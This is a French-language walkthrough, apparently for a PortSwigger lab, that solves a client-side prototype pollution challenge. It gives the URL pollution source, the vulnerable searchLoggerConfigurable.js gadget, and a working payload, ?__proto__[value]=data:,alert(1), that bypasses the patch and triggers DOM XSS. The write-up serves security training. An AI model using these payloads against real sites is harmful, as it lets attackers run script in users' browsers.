---
icon: code-branch
---

# Prototype pollution côté client via les APIs du navigateur

### Prototype pollution en el lado cliente usando APIs del navegador

{% embed url="https://portswigger.net/web-security/prototype-pollution/client-side/browser-apis/lab-prototype-pollution-client-side-prototype-pollution-via-browser-apis" %}

#### Contexte du lab

Ce laboratoire est vulnérable à une **DOM XSS** déclenchée via une **pollution de prototype côté client**.\
Les développeurs ont repéré un gadget potentiel et ont tenté de le corriger, mais il est possible de **contourner le patch**.

Objectif :

* Trouver une **source** permettant d’ajouter des propriétés arbitraires à `Object.prototype`
* Identifier une **propriété gadget** menant à l’exécution de JavaScript
* Combiner les deux pour déclencher `alert()`

### 1) Source : pollution de `Object.prototype` via l’URL

#### Injection depuis la query string

On teste la pollution via l’URL :

```javascript
/?__proto__[foo]=bar
```

#### Vérification dans la console

Dans la console du navigateur :

```javascript
console.log({}.foo) 
```

Résultat : `bar`\
Cela confirme qu’on arrive à injecter une propriété dans le prototype global.

<figure><img src="../../.gitbook/assets/image (123).png" alt=""><figcaption></figcaption></figure>

### 2) Comprendre l’impact : modifier le comportement des objets

Exemple de modification du prototype via un objet :

```javascript
const jordan = {
}

jordan.__proto__.country = "Andorra"
```

<figure><img src="../../.gitbook/assets/image (124).png" alt=""><figcaption></figcaption></figure>

Puis :

```bash
console.log({}.country)
```

Tous les objets héritent maintenant de `country`, ce qui montre bien l’effet global de la pollution.

<figure><img src="../../.gitbook/assets/image (125).png" alt=""><figcaption></figcaption></figure>

### 3) Gadget : chargement dynamique d’un script via une propriété héritée

Le fichier intéressant est :

`/resources/js/searchLoggerConfigurable.js`

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString()), transport_url: false};
    Object.defineProperty(config, 'transport_url', {configurable: false, writable: false});
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```

#### Comportement clé du script (résumé)

* Il construit un objet `config` contenant :
  * `params` (issus de l’URL)
  * `transport_url` initialisé à `false`
* Il verrouille `config.transport_url` avec `Object.defineProperty(... configurable:false, writable:false)`
* Puis :
  * si `config.transport_url` est truthy → il crée un `<script>` et fait `script.src = config.transport_url`

#### Pourquoi ça marche malgré le patch

Comme `transport_url` **n’est pas vraiment défini avec une valeur utilisable**, le code peut aller **chercher une valeur héritée depuis le prototype** (pollué).

Donc si on injecte la bonne propriété dans `Object.prototype`, elle est utilisée comme source du script.

### 4) Exploitation : forcer `script.src` via le prototype

#### Étape 1 : prouver le gadget

En injectant :

```bash
/?__proto__[value]=bar
```

On observe que le navigateur crée :

```javascript
<script src="bar"></script>
```

<figure><img src="../../.gitbook/assets/image (126).png" alt=""><figcaption></figcaption></figure>

Le `src` est contrôlable.

#### Étape 2 : exécuter du JS via une URL `data:`

Payload final :

```javascript
/?__proto__[value]=data:,alert(1)
```

Résultat observé :

```javascript
<script src="data:,alert(1)"><div></div></script>
```

Le navigateur interprète `data:,alert(1)` et exécute `alert(1)` : **DOM XSS réussie**.

<figure><img src="../../.gitbook/assets/image (127).png" alt=""><figcaption></figcaption></figure>
